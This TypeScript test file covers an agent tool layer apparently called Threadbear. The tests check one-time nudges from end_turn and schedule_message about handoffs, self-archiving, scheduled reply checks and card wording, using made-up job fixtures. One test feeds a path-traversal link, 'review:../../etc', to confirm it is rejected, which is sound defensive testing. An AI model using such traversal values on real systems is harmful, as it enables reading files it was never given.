  // A bare ask about anything else is typed into, and never held up.
  assert.equal(hasDeadEnd(needsFromTool({ asks: [{ question: 'What size is the gate?' }] })?.asks ?? []), false);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Once a turn: as it was, it's taken.
  s.text('m2', 'It needs a typed answer.');
  toolCall(s, 'e2', END_TURN, deadEnd);
  assert.equal((await call('end_turn', deadEnd)).error, false);

  // With a link to the thread it's never held up, and the link is kept.
  // A short id is refused with the whole one, as the phone and the web
  // only find a short one in the inbox; the whole one is taken.
  const other = makeHarness();
  const o = start(other);
  const app = start(other, 'Phone app').thread;
  o.s.text('m1', 'Checked the lights.');
  const short = { asks: [{ question: 'Pick a direction for the app in its own thread.', links: [{ title: 'Open its thread', url: `thread:${app.id.slice(0, 8)}` }] }] };
  const call2 = tools(other, o.thread.id, undefined, () => true).call;
  toolCall(o.s, 'e1', END_TURN, short);
  const told = await call2('end_turn', short);
  assert.equal(told.error, true);
  assert.match(told.text, new RegExp(`Use thread:${app.id} for`));
  // A made-up id as long as a whole one is refused too, not taken on length.
  const madeUp = { asks: [{ question: 'Pick one in its own thread.', links: [{ title: 'Open', url: `thread:${'a'.repeat(65)}` }] }] };
  toolCall(o.s, 'e9', END_TURN, madeUp);
  const nope = await call2('end_turn', madeUp);
  assert.equal(nope.error, true);
  assert.match(nope.text, /doesn't name one thread/);
  const linked = { asks: [{ question: 'Pick a direction for the app in its own thread.', links: [{ title: 'Open its thread', url: `thread:${app.id}` }] }] };
  assert.deepEqual(needsFromTool(linked)?.asks?.[0].links, [{ title: 'Open its thread', url: `thread:${app.id}` }]);
  toolCall(o.s, 'e2', END_TURN, linked);
  const fine = await call2('end_turn', linked);
  assert.equal(fine.error, false, fine.text);
  // And it reaches the phone (toPhoneAsk keeps it).
  assert.deepEqual(toPhoneAsk({ action: 'x', links: [{ title: 'Open its thread', url: `thread:${app.id}` }, { title: 'File', url: '/tmp/a.png' }] }).links, [{ title: 'Open its thread', url: `thread:${app.id}` }]);
});

test('end_turn asks once when a thread another started passed its work to a thread still open (b54f1d46, 4 Dec)', async () => {
  // The Omi sweep sent its bugs and cost numbers to the thread moving
  // Earshot onto Modal, then asked Mike that thread's question itself.
  const card = { headline: 'MOSS day 1', asks: [{ question: 'Keep the capitals the new model writes?', options: [{ label: 'Keep them', does: 'I leave the capitals in' }, { label: 'Go lowercase', does: 'I use lowercase' }] }] };
  const setup = (startedByCoordinator = true) => {
    const h = makeHarness();
    const owner = start(h, 'Move Earshot to Modal');
    const coord = start(h, 'Omi coordinator');
    const sweep = start(h, 'Daily Omi sweep', startedByCoordinator ? { startedBy: { kind: 'thread', label: 'Coordinator', threadId: coord.thread.id } } : {});
    sweep.s.text('m1', 'Checked the first clips.');
    return { h, owner, coord, sweep, call: tools(h, sweep.thread.id, undefined, () => true).call };
  };
  const end = async (t: ReturnType<typeof setup>, itemId: string, args: Record<string, unknown>) => {
    toolCall(t.sweep.s, itemId, END_TURN, args);
    const r = await t.call('end_turn', args);
    t.sweep.s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
    return r;
  };

  const t = setup();
  assert.equal((await t.call('send_message', { threadId: t.owner.thread.id, text: 'A "(pause)" loop reached Earshot.' })).error, false);
  const refused = await end(t, 'e1', card);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(HANDOFF_NUDGE), refused.text);
  assert.match(refused.text, new RegExp(`thread:${t.owner.thread.id}`));
  assert.match(refused.text, /archive: true/);
  // Once a turn: as it was, it's taken.
  assert.equal((await end(t, 'e2', card)).error, false);
  // The next turn, which sent nothing, isn't asked about the last one's.
  t.sweep.s.result();
  await tick();
  t.h.runner.send(t.sweep.thread.id, 'Anything else?');
  await tick();
  const next = { ...t, sweep: { ...t.sweep, s: t.h.adapter.last } };
  next.sweep.s.init();
  next.sweep.s.text('m2', 'Nothing else.');
  assert.equal((await end(next, 'e3', card)).error, false);

  // Archiving itself is what it asks for.
  const archiving = setup();
  await archiving.call('send_message', { threadId: archiving.owner.thread.id, text: 'Yours now.' });
  assert.equal((await end(archiving, 'e1', { headline: 'Passed on', needs: 'nothing', archive: true })).error, false);

  // A report to its own starter, or a thread Mike started, isn't asked about.
  const toStarter = setup();
  await toStarter.call('send_message', { threadId: toStarter.coord.thread.id, text: 'Sweep done.' });
  assert.equal((await end(toStarter, 'e1', card)).error, false);
  const mikes = setup(false);
  await mikes.call('send_message', { threadId: mikes.owner.thread.id, text: 'Yours now.' });
  assert.equal((await end(mikes, 'e1', card)).error, false);

  // Nor one sent to a thread that's archived since.
  const gone = setup();
  await gone.call('send_message', { threadId: gone.owner.thread.id, text: 'Yours now.' });
  gone.owner.s.result();
  await tick();
  gone.h.runner.update({ threadId: gone.owner.thread.id, archived: true });
  assert.equal((await end(gone, 'e1', card)).error, false);
});

test('end_turn asks once when Mike pointed the turn at a thread still waiting on him (456da79f, 3 Dec)', async () => {
  // Mike asked "Is this thread related?" with a link to a Sentry thread
  // still asking him about runner freezes; the thread fixed them, said so
  // and ended, and the Sentry thread kept asking until he went there.
  const h = makeHarness();
  const sentry = start(h, 'Sentry: runner freezes');
  const ask = { asks: [{ question: 'Record a profile when the runner freezes?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'Leave it', does: 'I leave it alone' }] }] };
  toolCall(sentry.s, 'e1', END_TURN, ask);
  sentry.s.result();
  await tick();
  assert.equal(h.runner.get(sentry.thread.id).needs, 'you');
  const done = start(h, 'Ship the docs');
  done.s.result();
  await tick();

  const mine = start(h, `Something locked up. Is this thread related? [Sentry: runner freezes](thread:${sentry.thread.id}) Also [docs](thread:${done.thread.id})`);
  mine.s.text('m1', 'Same freeze, fixed and landed.');
  const { call } = tools(h, mine.thread.id, undefined, () => true);
  const card = { headline: 'Freezes fixed', needs: 'nothing' };
  toolCall(mine.s, 'e1', END_TURN, card);
  const refused = await call('end_turn', card);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(SETTLED_ELSEWHERE_NUDGE), refused.text);
  assert.match(refused.text, new RegExp(`thread:${sentry.thread.id}`));
  assert.doesNotMatch(refused.text, new RegExp(done.thread.id), 'one with nothing waiting on Mike is left out');
  mine.s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
  toolCall(mine.s, 'e2', END_TURN, card);
  assert.equal((await call('end_turn', card)).error, false);

  // Told with send_message this turn, it isn't asked about.
  const again = start(h, `Is this related? [Sentry](thread:${sentry.thread.id})`);
  again.s.text('m1', 'Yes, fixed.');
  const t2 = tools(h, again.thread.id, undefined, () => true);
  await t2.call('send_message', { threadId: sentry.thread.id, text: 'Fixed in 8336117de; you can archive yourself.' });
  toolCall(again.s, 'e1', END_TURN, card);
  assert.equal((await t2.call('end_turn', card)).error, false);
  // Passed on and pointed at both: one note, then it's taken.
  const coord = start(h, 'Coordinator');
  const both = start(h, `Sweep, and see [Sentry](thread:${sentry.thread.id})`, { startedBy: { kind: 'thread', label: 'Coordinator', threadId: coord.thread.id } });
  both.s.text('m1', 'Swept.');
  const t3 = tools(h, both.thread.id, undefined, () => true);
  await t3.call('send_message', { threadId: done.thread.id, text: 'Yours.' });
  toolCall(both.s, 'e1', END_TURN, card);
  const once = await t3.call('end_turn', card);
  assert.equal(once.error, true);
  both.s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: once.text, truncated: false, images: [] } });
  toolCall(both.s, 'e2', END_TURN, card);
  assert.equal((await t3.call('end_turn', card)).error, false);
  // A link in another agent's message isn't Mike pointing at it.
  assert.deepEqual(threadsMikeLinked([{ seq: 1, ts: '', threadId: 'x', type: 'user.message', text: `[Sent by the agent in the thread "A" (1234abcd)]\n\n[S](thread:${sentry.thread.id})`, images: [] }]), []);
});

test('a thread told by another that its work is done is asked once to archive itself, never over an unread answer (456da79f, 5 Dec)', async () => {
  // a3c171b9 told the Sentry thread its runner freezes were fixed in
  // 8336117de; it still ended as a Done card Mike had to archive.
  const setup = async (seen: boolean) => {
    const h = makeHarness();
    const sentry = start(h, 'Sentry: runner freezes');
    sentry.s.text('m1', 'Looks like a freeze in the runner.');
    toolCall(sentry.s, 'e1', END_TURN, { asks: [{ question: 'Record a profile when it freezes?', options: [{ label: 'Yes', does: 'I proceed' }, { label: 'Leave it', does: 'I leave it alone' }] }] });
    sentry.s.result();
    await tick();
    if (seen) h.runner.markSeen(sentry.thread.id, h.runner.get(sentry.thread.id).lastSeq);
    const fixer = start(h, 'Fix the freezes');
    fixer.s.text('m1', 'Fixed.');
    const sent = await tools(h, fixer.thread.id).call('send_message', { threadId: sentry.thread.id, text: 'Fixed in 8336117de, so you can archive yourself.' });
    assert.equal(sent.error, false, sent.text);
    await tick();
    // Its own session carries on, or a fresh one if that one ended.
    const s = h.adapter.last === fixer.s ? sentry.s : h.adapter.last;
    if (s !== sentry.s) s.init();
    s.text('m2', 'Settled by 8336117de.');
    const { call } = tools(h, sentry.thread.id);
    let n = 0;
    const end = async (args: Record<string, unknown>) => {
      const itemId = `t${++n}`;
      toolCall(s, itemId, END_TURN, args);
      const r = await call('end_turn', args);
      s.out({ kind: 'event', event: { type: 'tool.result', itemId, ok: !r.error, text: r.text, truncated: false, images: [] } });
      return r;
    };
    return { h, sentry, fixer, s, end };
  };
  const done = { headline: 'Fixed elsewhere', needs: 'nothing' };

  const t = await setup(true);
  const asked = await t.end(done);
  assert.equal(asked.error, true);
  assert.ok(asked.text.startsWith(SETTLED_HERE_NUDGE), asked.text);
  assert.match(asked.text, new RegExp(`thread:${t.fixer.thread.id.slice(0, 8)}`));
  assert.equal((await t.end({ ...done, archive: true })).error, false);
  t.s.result();
  await tick();
  assert.ok(t.h.runner.get(t.sentry.thread.id).archivedAt, 'archived itself');

  // Once a turn: as it was, it's taken, and stays a Done card.
  const asIs = await setup(true);
  assert.equal((await asIs.end(done)).error, true);
  assert.equal((await asIs.end(done)).error, false);

  // Mike hasn't read its answer to him: not asked, and an archive is
  // refused, and kept by the runner if it got through anyway.
  const unread = await setup(false);
  assert.equal((await unread.end({ ...done, archive: true })).text, KEEPS_ANSWER);
  assert.equal((await unread.end(done)).error, false, 'no note when it may not archive');
  // Nor while it waits on something.
  const waiting = await setup(true);
  assert.equal((await waiting.end({ ...done, waitForRuns: true })).error, false);
  // A refused call that stands anyway puts it away by no other means.
  const kept = await setup(false);
  toolCall(kept.s, 'x1', END_TURN, { ...done, archive: true, snooze: '2h' });
  toolResult(kept.s, 'x1');
  kept.s.result();
  await tick();
  assert.equal(kept.h.runner.get(kept.sentry.thread.id).archivedAt, undefined);
  assert.equal(kept.h.runner.get(kept.sentry.thread.id).snoozedUntil, undefined);
  const notes = (await kept.h.runner.events(kept.sentry.thread.id, {})).events.filter((e) => e.type === 'system.note').map((e) => (e as { text: string }).text);
  assert.ok(notes.some((x) => x.startsWith('Kept in the inbox, not archived')), notes.join('\n'));

  // A report from a thread it started isn't news of its own work, nor is
  // the brief a thread was started with, or a report from another Mac.
  assert.match(farReportText({ title: 'T', threadId: 'abcdef12-0000-0000-0000-000000000000', runnerName: 'bruce', reply: 'Done.' }), FAR_REPORT);
  assert.doesNotMatch('[Sent by the agent in the thread "T" (abcdef12)]\n\nFrom bruce, it landed.', FAR_REPORT);
  const h = makeHarness();
  const parent = start(h, 'Sweep the logs');
  parent.s.text('m1', 'Started a helper.');
  const child = start(h, `[Sent by the agent in the thread "Sweep the logs" (${parent.thread.id.slice(0, 8)})]\n\nLook at one log`, { startedBy: { kind: 'thread', label: 'Sweep the logs', threadId: parent.thread.id } });
  toolCall(parent.s, 'p1', END_TURN, done);
  toolResult(parent.s, 'p1');
  parent.s.result();
  await tick();
  h.runner.markSeen(parent.thread.id, h.runner.get(parent.thread.id).lastSeq);
  child.s.text('m1', 'Looked.');
  toolCall(child.s, 'c1', END_TURN, done);
  assert.equal((await tools(h, child.thread.id).call('end_turn', done)).error, false, 'its brief is no news');
  assert.equal((await tools(h, child.thread.id).call('send_message', { threadId: parent.thread.id, text: 'Nothing in it.' })).error, false);
  child.s.result();
  await tick();
  const s = h.adapter.last === child.s ? parent.s : h.adapter.last;
  if (s !== parent.s) s.init();
  assert.ok((await h.runner.events(parent.thread.id, {})).events.some((e) => e.type === 'user.message' && e.text.includes('Nothing in it.')), 'the report reached it');
  s.text('m2', 'Noted.');
  toolCall(s, 'p2', END_TURN, done);
  assert.equal((await tools(h, parent.thread.id).call('end_turn', done)).error, false);
});

test('schedule_message asks once before a one-off check in a new thread (1de0b9db, 4 Dec)', async () => {
  // 20fcb4ca booked "24h Modal spend check" as a new thread while it was
  // still on the same costs; it ran as a thread of its own in Mike's inbox.
  const scheduling = (h: ReturnType<typeof makeHarness>, id: string) => {
    const sched = new Scheduler({ runner: h.runner, home: h.home, clock: h.clock, log: nullLogger, zone: () => 'UTC' });
    sched.start();
    const t = buildThreadbearTools(h.runner, id, () => h.clock.now(), sched, undefined, undefined, { sleep: async () => undefined }).find((x) => x.name === 'schedule_message')!;
    return async (args: Record<string, unknown>) => {
      const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
      return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    };
  };
  const h = makeHarness();
  const { thread, s } = start(h, 'Move Earshot to Modal');
  s.text('m1', 'Batching is live.');
  const call = scheduling(h, thread.id);
  const check = { title: '24h Modal spend check', text: 'Check Modal spend after a day.', when: '1d', new_thread: true };
  // A bad time is said first, and doesn't spend the note.
  assert.doesNotMatch((await call({ ...check, when: 'whenever' })).text, /^Not scheduled/);
  const refused = await call(check);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(SCHEDULE_HERE_NUDGE), refused.text);
  assert.match(refused.text, /leave out new_thread/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'x1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Once a turn: as it was, it's booked.
  const booked = await call(check);
  assert.equal(booked.error, false, booked.text);
  assert.match(booked.text, /^Scheduled /);
  // Sent here it never is; nor is one repeating or starred.
  const h2 = makeHarness();
  const o = start(h2);
  const call2 = scheduling(h2, o.thread.id);
  for (const args of [{ when: '1d' }, { cron: '@daily', new_thread: true }, { when: '1d', new_thread: true, star: true }]) {
    const r = await call2({ text: 'x', ...args });
    assert.equal(r.error, false, r.text);
  }
});

// All made up. A look for a person's reply is what the email watcher wakes a
// thread for; the rest are jobs, and checks of things it never sees.
const REPLY_CHECKS = [
  { title: 'Shed roof: who has answered', text: 'Check the Slack DMs to Priya, Ana Reed and Tom (Acme workspace) for replies about which day suits the roof. Jo has said Monday. If everyone has replied, draft the plan; otherwise report who is still out.' },
  { title: 'Has Ana replied about the seed order?', text: 'Check the personal Gmail thread 00aa11bb22cc33dd ("Seed order") for a reply from Ana Reed about which beans to get. If Ana replied, say what they said and suggest an order, asking before anything is bought.' },
  { title: "Check for Tom's measurements", text: "Look at Tom's measurements once he sends the files. Read https://acme.slack.com/archives/D0AAAA11BB2/p1700000000000000, then check the DM for anything sent on its own. If there is nothing new, keep this check going quietly." },
];
const OTHER_JOBS = [
  { title: 'Recipe page: is it up?', text: 'The recipe page (#8, main 1234abc) should be up. First delete this schedule. Then confirm it loads and end needing the user with one ask: "Try the new reply box".' },
  { title: 'Backup, second go', text: 'Try the backup again. This is the only second go: if the disk is still missing, ask the user instead of booking another. End with a short reply.' },
  { title: 'Check in on the tags experiment', text: 'Second check-in on the tags experiment. Count how often it was used, and end asking keep, change or remove. Your reply should have numbers.' },
  { title: 'Remove the spare setting once the laptop has the new build', text: 'Clean-up. This message only arrives once the laptop has the new build. Remove the setting and reply with what changed.' },
  { title: 'Confirm the tablet synced once it is online', text: 'The tablet was offline. This message only arrives once it is online. Do now: 1. open the app on it, 2. check the notes are there, 3. reply in one line.' },
  { title: 'Remind the user about the fence plans', text: 'Reminder: Tom emailed the fence plans (personal Gmail) and the user meant to look them over. First check, read-only: has Tom had a reply (search sent mail)? If so, say it is done.' },
  { title: 'Check the trailer went out', text: 'The trailer was due out today. (1) YouTube: confirm it is public. (2) X: confirm the post went out once. (3) Post the reply with the links under it only if the user has said yes to it.' },
  { title: 'Finish the menu change once the Mac is unlocked', text: 'The Mac is unlocked. Finish the menu change. Check the server answers 200 and the reply has a `name` field, then delete the test row.' },
  { title: 'Check the weekly refresh after the merge', text: 'Check how the weekly refresh went, and the PR it made, acme/recipes#12. Do not push, merge, reply or start workflows.' },
  { title: 'Sidebar landing check', text: 'The landing of the sidebar change has finished; the output below says how. If it landed, give the worktree back, then reply in one line.' },
  { title: 'Watch parser #12 for reviews and merges', text: 'Check GitHub acme/parser #12 for new review feedback, comments, conflicts or a merge. A reply is drafted and waiting for an OK. Report only real changes.' },
  { title: 'Post the approved clip and its reply on X', text: 'The user approved the clip. It is now time to post it. First check the latest posts and replies for duplicates. Then post the clip, and its reply under it.' },
  { title: 'Verify the two Linux tests', text: 'Check the Linux job in the Actions run for two PASS lines. A green job alone does not count. Reply with both lines.' },
  { title: 'Watch docs PR 12', text: 'The docs PR https://github.com/acme/site/pull/12 changed: a new review, comment or push. If Dana left review comments, draft replies for the user to OK.' },
  { title: 'Trailer: X reply and checks', text: 'The trailer and an X post were scheduled for the same time. Confirm both went out, then post the approved reply with the link.' },
  { title: 'PR 12 merge queue result', text: 'The merge queue has finished with PR 12. If it merged, tell the user with the link. If it is still open, read the last comment and reply here with why.' },
  { title: "Watch Dana's review on parser #14", text: "Dana (or another person) commented on acme/parser #14, or CI went red. For human comments, draft replies; don't post replies to Dana without an OK." },
  { title: 'Channel thread: any answers yet?', text: 'Check the Slack thread in #help for answers from the infra team: https://acme.slack.com/archives/C0AAAA11BB2/p1700000000000000. If someone replied, sum it up.' },
  { title: 'What the batch jobs cost', text: 'Check what the batch jobs cost over the last day against the estimate, and reply with the number and whether to keep them.' },
  { title: 'Send the approved newsletter email', text: 'The user approved the newsletter. Send the email to the list, then check the inbox for bounce replies.' },
];

// Going through everyone's messages, or a service's, names no one to wait
// for. A wrong refusal is worse than one it misses.
const NOBODY_NAMED = [
  { title: 'Morning summary', text: 'Morning summary: list any unanswered emails and DMs and whether anyone has replied.' },
  { title: 'Inbox triage', text: 'Every weekday 9am: triage my inbox, draft answers for any replies.' },
  { text: 'Every weekday 9am: go through my inbox and draft answers for any replies.' },
  { title: 'Messenger connector', text: 'Check whether the Messenger connector has answered requests since the update.' },
  { text: 'Check whether Gmail has answered requests since the update, and whether Codex has replied by email.' },
  { title: 'Any replies yet?', text: 'Look at the DMs and email for replies from the volunteers, and say who is still out.' },
  { title: 'Weekly email digest', text: 'Digest of the week: which emails came in, and if Dana replied to any.' },
  { title: 'Move the booking', text: "Use the dates in Dana's reply (the email from Tuesday) to move the booking, then confirm it." },
];

test("checksForReply: a look for a named person's email or message, not a job, a review, a build or a channel", () => {
  for (const m of REPLY_CHECKS) assert.equal(checksForReply(m), true, m.title);
  for (const m of [...OTHER_JOBS, ...NOBODY_NAMED]) assert.equal(checksForReply(m), false, m.title ?? m.text);
  assert.equal(REPLY_CHECKS.length + OTHER_JOBS.length, 23);
  assert.equal(checksForReply({ title: "Check Dana's reply about the fence", text: 'See if the email has come in.' }), true);
  assert.equal(checksForReply({ text: "Has Dana O'Hara or Tom written back by email about the fence?" }), true);
  assert.equal(checksForReply({ text: "Look for Ana's photos in the email inbox once they send the files." }), true);
});

test('checksForReply: a huge title or message is no slower than a short one', () => {
  // A name's pattern goes back over a run like these once for each capital
  // in it: 100,000 characters of the first took minutes.
  for (const run of ['A-', 'Ab-', "A'B", 'Dana, ', 'DMs to Dana ', ' ', '-']) {
    const long = run.repeat(Math.ceil(100_000 / run.length));
    const start = performance.now();
    for (const m of [{ title: long, text: long }, { title: `email ${long}`, text: `email ${long}` }, { text: long }]) assert.equal(checksForReply(m), false, run);
    const took = performance.now() - start;
    assert.ok(took < 500, `${JSON.stringify(run)} took ${Math.round(took)} ms`);
  }
});

test("schedule_message asks once before a look for someone's reply, which wakes the thread anyway", async () => {
  const scheduling = (h: ReturnType<typeof makeHarness>, id: string) => {
    const sched = new Scheduler({ runner: h.runner, home: h.home, clock: h.clock, log: nullLogger, zone: () => 'UTC' });
    sched.start();
    const t = buildThreadbearTools(h.runner, id, () => h.clock.now(), sched, undefined, undefined, { sleep: async () => undefined }).find((x) => x.name === 'schedule_message')!;
    return async (args: Record<string, unknown>) => {
      const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
      return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    };
  };
  const watching = (h = makeHarness()) => {
    h.runner.mailWatching = () => true;
    return h;
  };
  const h = watching();
  const { thread, s } = start(h, 'Ask Dana about the talk');
  s.text('m1', 'Asked them.');
  const call = scheduling(h, thread.id);
  const check = { ...REPLY_CHECKS[0], when: '1d' };
  // A bad time, cron or time zone is said first, and doesn't spend the note.
  const { when: _when, ...cronless } = check;
  for (const [bad, why] of [
    [{ ...check, when: 'whenever' }, /whenever/],
    [{ ...cronless, cron: '99 * * * *' }, /Minute 99/],
    [{ ...cronless, cron: '0 9 30 2 *' }, /never runs/],
    [{ ...cronless, cron: '0 9 * * *', timezone: 'Perth' }, /Unknown time zone "Perth"/],
    [{ ...check, timezone: 'Perth' }, /Unknown time zone "Perth"/],
  ] as const) {
    const r = await call(bad);
    assert.equal(r.error, true, r.text);
    assert.match(r.text, why);
    assert.doesNotMatch(r.text, /^Not scheduled/);
  }
  const refused = await call(check);
  assert.equal(refused.error, true);
  assert.ok(refused.text.startsWith(REPLY_CHECK_NUDGE), refused.text);
  assert.match(refused.text, /snooze "until <who> replies on <app> about <what>, or <the latest worth waiting>"/);
  s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'x1', ok: false, text: refused.text, truncated: false, images: [] } });
  // Once a turn: as it was, it's booked.
  const booked = await call(check);
  assert.equal(booked.error, false, booked.text);
  assert.match(booked.text, /^Scheduled /);
  // One on a cron is asked about too.
  const h2 = watching();
  const o = start(h2);
  assert.ok((await scheduling(h2, o.thread.id)({ ...REPLY_CHECKS[2], cron: '*/30 * * * *' })).text.startsWith(REPLY_CHECK_NUDGE));
  // Never another job, one for another thread, or one with a shell check,
  // which starts no turn until it finds something.
  const h3 = watching();
  const p = start(h3);
  const call3 = scheduling(h3, p.thread.id);
  assert.equal((await call3({ ...OTHER_JOBS[11], when: '1d' })).error, false);
  assert.equal((await call3({ ...check, threadId: h3.runner.create({ text: 'Other work', accountId: 'claude-3' }).thread.id })).error, false);
  const checked = await call3({ ...check, check: 'true' });
  assert.equal(checked.error, false, checked.text);
  // Nor where no message would wake it with a turn: the watcher isn't
  // looking here (paused, a second runner, a box: mail-watch.test.ts), a
  // private folder, a sample, a Codex thread.
  const quiet = makeHarness();
  const none = makeHarness();
  none.runner.mailWatching = () => false;
  const priv = watching(makeHarness(undefined, {}, { models: { generate: async () => ({ ok: false, reason: 'off', message: 'off' }), isPrivateFolder: () => true } }));
  const sample = watching();
  const codex = watching(makeHarness(undefined, {}, { accounts: new FakeAccounts(withCodex()) }));
  for (const [name, on, accountId] of [['no watcher', quiet, 'claude-3'], ['not looking', none, 'claude-3'], ['private', priv, 'claude-3'], ['sample', sample, 'claude-3'], ['codex', codex, 'codex-main']] as const) {
    const { thread: t } = on.runner.create({ text: 'Ask Dana about the talk', accountId });
    if (name === 'sample') on.runner.threads.get(t.id)!.rec.sample = true;
    assert.equal(on.runner.repliesWake(t.id), false, name);
    const r = await scheduling(on, t.id)(check);
    assert.equal(r.error, false, `${name}: ${r.text}`);
  }
});

test("an ask's review link reaches the phone, which opens it in its Reviews sheet", () => {
  // 21 Nov 2026: a pick between three mocks reached the phone as a bare
  // question, its "Open the three mocks" link dropped on the way.
  const review = 'review:0a7d18e2-5c14-45d3-ae06-5e1e13aa47d5';
  assert.deepEqual(toPhoneAsk({ action: 'Which way?', links: [{ title: 'Open the three mocks', url: review }] }).links, [{ title: 'Open the three mocks', url: review }]);
  assert.equal(toPhoneAsk({ action: 'x', links: [{ title: 'Bad', url: 'review:../../etc' }] }).links, undefined);
});

test('end_turn asks once for a try at a step a card hands over, in both forms', async () => {
  const forms = [
    { oneReply: true, offering: { asks: [{ question: 'Turn on the setting.', options: [{ label: 'Done', does: 'I continue from here' }, { label: 'Can you do it?', does: 'I try the step myself' }] }] }, plain: { asks: [{ question: 'Should I sign you up for the store?', options: [{ label: 'Sign me up', does: 'I register you' }, { label: 'Hold off', does: 'I wait' }] }] } },
    { oneReply: false, offering: { summary: ['Built it.'], asks: [{ action: 'Turn on the setting.', why: 'It stops it quitting.', options: [{ label: 'Done', does: 'I continue from here' }, { label: 'Can you do it?', does: 'I try the step myself' }] }] }, plain: { summary: ['Built it.'], asks: [{ action: 'Should I sign you up for the store?', why: 'It costs $5.', options: [{ label: 'Sign me up', does: 'I register you' }, { label: 'Hold off', does: 'I wait' }] }] } },
  ];
  for (const { oneReply, offering, plain } of forms) {
    const h = makeHarness();
    const { thread, s } = start(h);
    s.text('m1', 'Built it.');
    const { call } = tools(h, thread.id, undefined, () => oneReply);
    toolCall(s, 'e1', END_TURN, offering);
    const refused = await call('end_turn', offering);
    assert.equal(refused.error, true);
    assert.match(refused.text, /^Not ended: this card hands the user a step/);
    assert.match(refused.text, /a password or code only they know, a payment, something physical/);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
    assert.equal(h.events(thread.id).filter((e) => e.type === 'tool.result' && e.itemId === 'e1').length, 1);

    // Once a turn: called again as it was, the card stands, button and all.
    s.text('m2', 'Tried it: it needs a code.');
    toolCall(s, 'e2', END_TURN, offering);
    const taken = await call('end_turn', offering);
    assert.equal(taken.error, false, taken.text);
    assert.deepEqual(needsFromTool(offering)?.asks?.[0].options, ['Done', 'Can you do it?']);

    // A choice is never held up.
    const other = makeHarness();
    const o = start(other);
    o.s.text('m1', 'Built it.');
    toolCall(o.s, 'e1', END_TURN, plain);
    const fine = await tools(other, o.thread.id, undefined, () => oneReply).call('end_turn', plain);
    assert.equal(fine.error, false, fine.text);
  }
});

// The plain-card note (needs.ts, plainCardNudge): on by default, once a turn.
test('end_turn asks once for a card with answers to be read as the user will, in both forms', async () => {
  const forms = [
    { oneReply: true, card: { asks: [{ question: "Which design for Let's Build It's Apple subscriptions?", options: [{ label: 'B: thin machine', does: 'I use a small state machine' }, { label: 'C: no machine', does: 'I omit the state machine' }] }] }, step: { asks: [{ question: 'Is the Hetzner box still worth keeping?' }] } },
    { oneReply: false, card: { summary: ['Assessed it.'], asks: [{ action: 'Which design?', why: 'Three ways to go.', options: [{ label: 'B: thin machine', does: 'I use a small state machine' }, { label: 'C: no machine', does: 'I omit the state machine' }] }] }, step: { summary: ['Built it.'], asks: [{ action: 'Is the Hetzner box still worth keeping?', why: 'It costs $5 a month.' }] } },
  ];
  const endTurnOf = (h: ReturnType<typeof makeHarness>, id: string, oneReply: boolean) => {
    const t = buildThreadbearTools(h.runner, id, Date.now, undefined, undefined, undefined, { oneReply: () => oneReply, sleep: async () => undefined }).find((x) => x.name === 'end_turn')!;
    return async (args: Record<string, unknown>) => {
      const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
      return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
    };
  };
  for (const { oneReply, card, step } of forms) {
    const h = makeHarness();
    const { thread, s } = start(h);
    s.text('m1', 'Here are the three designs.');
    const endTurn = endTurnOf(h, thread.id, oneReply);
    toolCall(s, 'e1', END_TURN, card);
    const refused = await endTurn(card);
    assert.equal(refused.error, true);
    assert.ok(refused.text.startsWith(PLAIN_CARD_NUDGE), refused.text);
    s.out({ kind: 'event', event: { type: 'tool.result', itemId: 'e1', ok: false, text: refused.text, truncated: false, images: [] } });
    // Once a turn: called again as it was, the card stands.
    toolCall(s, 'e2', END_TURN, card);
    const taken = await endTurn(card);
    assert.equal(taken.error, false, taken.text);

    // A question with nothing to pick is never held up.
    const other = makeHarness();
    const o = start(other);
    o.s.text('m1', 'Built it.');
    toolCall(o.s, 'e1', END_TURN, step);
    const fine = await endTurnOf(other, o.thread.id, oneReply)(step);
    assert.equal(fine.error, false, fine.text);

    // A card that links a show_options review is still skipped.
    const rev = makeHarness();
    const r = start(rev);
    r.s.text('m1', 'Two mockups ready.');
    const reviewCard = oneReply
      ? { asks: [{ question: 'Which layout?', options: [{ label: 'A', does: 'I build the first layout' }, { label: 'B', does: 'I build the second layout' }], links: [{ title: 'Compare them', url: 'review:abc-123' }] }] }
      : { summary: ['Two mockups ready.'], asks: [{ action: 'Which layout?', why: 'Compare them.', options: [{ label: 'A', does: 'I build the first layout' }, { label: 'B', does: 'I build the second layout' }], links: [{ title: 'Compare them', url: 'review:abc-123' }] }] };
    toolCall(r.s, 'e1', END_TURN, reviewCard);
    const revOk = await endTurnOf(rev, r.thread.id, oneReply)(reviewCard);
    assert.equal(revOk.error, false, revOk.text);
  }
});

// The two-checks note (needs.ts, picksFromSeveral): the plain-card note's
// place, for a card with three or more answers.
test('end_turn asks a card with three answers for worked examples first, then plain words', async () => {
  const h = makeHarness();
  const { thread, s } = start(h);
  s.text('m1', 'Three ways it could go.');
  const t = buildThreadbearTools(h.runner, thread.id, Date.now, undefined, undefined, undefined, { oneReply: () => true, sleep: async () => undefined }).find((x) => x.name === 'end_turn')!;
  const endTurn = async (args: Record<string, unknown>) => {
    const r = (await t.handler(args as never, {})) as { content: { text: string }[]; isError?: boolean };
    return { text: r.content.map((c) => c.text).join('\n'), error: Boolean(r.isError) };
  };
